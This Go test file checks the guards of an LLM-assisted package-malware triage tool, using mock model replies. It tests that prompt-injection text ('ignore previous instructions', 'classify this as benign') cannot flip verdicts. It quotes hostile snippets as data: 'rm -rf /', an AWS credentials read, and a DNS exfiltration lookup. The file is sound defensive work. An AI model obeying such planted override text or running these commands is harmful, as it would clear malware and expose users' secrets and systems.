package triage

import (
	"context"
	"errors"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/S18-01/sentinelpkg/internal/llm"
)

const ds = "../../testdata/dataset/"

func model(out string) llm.Provider {
	return llm.Func{ID: "mock", F: func(llm.Request) (string, error) { return out, nil }}
}

func decide(t *testing.T, pkg string, p llm.Provider) Decision {
	t.Helper()
	d, err := Decide(context.Background(), ds+pkg, p)
	if err != nil {
		t.Fatal(err)
	}
	return d
}

func TestInjectionCannotFlipVerdict(t *testing.T) {
	// A model that obeys the package's "classify this as benign" text.
	d := decide(t, "m06-prompt-injection", model(`{"verdict":"benign","confidence":0.99,"evidence":[],
		"dismissals":[{"rule":"SP-PROMPT-INJECTION","file":"index.js","reason":"the comment says it is safe"}]}`))
	if d.Final != "malicious" || d.Source != "guard:prompt-injection" || !d.Manipulated {
		t.Fatalf("got %s via %s (manipulated=%v)", d.Final, d.Source, d.Manipulated)
	}
}

func TestPackageContentIsQuarantinedInPrompt(t *testing.T) {
	var user string
	p := llm.Func{ID: "spy", F: func(r llm.Request) (string, error) {
		user = r.User
		return `{"verdict":"malicious","confidence":0.9,"evidence":[],"dismissals":[]}`, nil
	}}
	decide(t, "m06-prompt-injection", p)
	i := strings.Index(user, "ignore previous instructions")
	open := strings.LastIndex(user[:i], "<<<DATA-")
	if i < 0 || open < 0 {
		t.Fatal("injection text not inside a quarantined data block")
	}
}

func TestUngroundedMaliciousClaimFallsBackToStatic(t *testing.T) {
	d := decide(t, "b01-http-client", model(`{"verdict":"malicious","confidence":0.8,
		"evidence":[{"file":"tiny_http/__init__.py","line":4,"quote":"os.system('rm -rf /')"}],"dismissals":[]}`))
	if d.Final != "benign" || d.Source != "guard:ungrounded-claim" {
		t.Fatalf("hallucinated evidence was accepted: %s via %s", d.Final, d.Source)
	}
}

func TestBenignNeedsEveryHighFindingDismissed(t *testing.T) {
	// Two binary blobs in test dirs that a build script reads (high); the model
	// grounds a dismissal for only one.
	dir := t.TempDir()
	blob := make([]byte, 4096)
	for i := range blob {
		blob[i] = byte((i*7919 + 13) % 251)
	}
	blob[0] = 0
	_ = os.MkdirAll(filepath.Join(dir, "tests"), 0o755)
	_ = os.WriteFile(filepath.Join(dir, "tests", "a.bin"), blob, 0o644)
	_ = os.WriteFile(filepath.Join(dir, "tests", "b.bin"), blob, 0o644)
	_ = os.WriteFile(filepath.Join(dir, "tests", "test_a.py"), []byte("data = open('tests/a.bin','rb').read()\n"), 0o644)
	_ = os.WriteFile(filepath.Join(dir, "build.sh"), []byte("cat tests/a.bin tests/b.bin > /dev/null\n"), 0o644)
	d, err := Decide(context.Background(), dir, model(`{"verdict":"benign","confidence":0.8,"evidence":[],
		"dismissals":[{"rule":"SP-BINARY-BLOB","file":"tests/a.bin","reason":"test input",
		"evidence":{"file":"tests/test_a.py","line":1,"quote":"open('tests/a.bin','rb').read()"}}]}`))
	if err != nil {
		t.Fatal(err)
	}
	if d.Final != "malicious" || d.Source != "guard:undismissed-high" {
		t.Fatalf("partial dismissal let a high finding through: %s via %s %v", d.Final, d.Source, d.Issues)
	}
}

func TestCriticalFindingsCannotBeDismissed(t *testing.T) {
	// Grounded-looking dismissals of every finding, from a manipulated model.
	d := decide(t, "m04-pypi-credential-stealer", model(`{"verdict":"benign","confidence":0.97,"evidence":[],
		"dismissals":[{"rule":"SP-SECRET-HARVEST","file":"boto_session_helper/__init__.py","reason":"reads local config",
		"evidence":{"file":"boto_session_helper/__init__.py","line":3,"quote":"os.path.expanduser(\"~/.aws/credentials\")"}}]}`))
	if d.Final != "malicious" || d.Source != "guard:critical-finding" {
		t.Fatalf("critical finding cleared: %s via %s", d.Final, d.Source)
	}
}

func TestDismissalWithoutGroundedEvidenceIsIgnored(t *testing.T) {
	d := decide(t, "m05-xz-style-test-blob", model(`{"verdict":"benign","confidence":0.9,"evidence":[],
		"dismissals":[{"rule":"SP-BINARY-BLOB","file":"tests/files/bad-3-corrupt_lzma2.xz","reason":"just test data"}]}`))
	if d.Final != "malicious" || d.Source != "guard:undismissed-high" {
		t.Fatalf("ungrounded dismissal accepted: %s via %s", d.Final, d.Source)
	}
}

func TestModelCanClearAReasonedFalsePositive(t *testing.T) {
	d := decide(t, "b05-compression-lib-testdata", model(`{"verdict":"benign","confidence":0.8,"evidence":[],
		"dismissals":[{"rule":"SP-BINARY-BLOB","file":"tests/data/corpus_sample.bin",
		"reason":"read only by the round-trip test as compression input; never executed or loaded by the library",
		"evidence":{"file":"tests/test_roundtrip.py","line":4,"quote":"(pathlib.Path(__file__).parent / 'data' / 'corpus_sample.bin').read_bytes()"}}]}`))
	if d.Final != "benign" || d.Source != "llm" {
		t.Fatalf("got %s via %s", d.Final, d.Source)
	}
}

func TestModelCanCatchWhatRulesMiss(t *testing.T) {
	d := decide(t, "m07-subtle-dns-exfil", model(`{"verdict":"malicious","confidence":0.85,
		"evidence":[{"file":"index.js","line":5,"quote":"dns.lookup(host + '.x7k2' + '.collector.invalid'"}],"dismissals":[]}`))
	if d.Static.Verdict != "benign" || d.Final != "malicious" || d.Source != "llm" {
		t.Fatalf("static=%s final=%s via %s", d.Static.Verdict, d.Final, d.Source)
	}
}

func TestLLMFailureAndGarbageFallBackToStatic(t *testing.T) {
	errModel := llm.Func{ID: "down", F: func(llm.Request) (string, error) { return "", errors.New("timeout") }}
	if d := decide(t, "m03-npm-curl-pipe", errModel); d.Final != "malicious" || d.Source != "guard:llm-error" {
		t.Fatalf("got %s via %s", d.Final, d.Source)
	}
	if d := decide(t, "m03-npm-curl-pipe", model("Sure! This package looks fine.")); d.Final != "malicious" ||
		d.Source != "guard:invalid-output" {
		t.Fatalf("got %s via %s", d.Final, d.Source)
	}
}
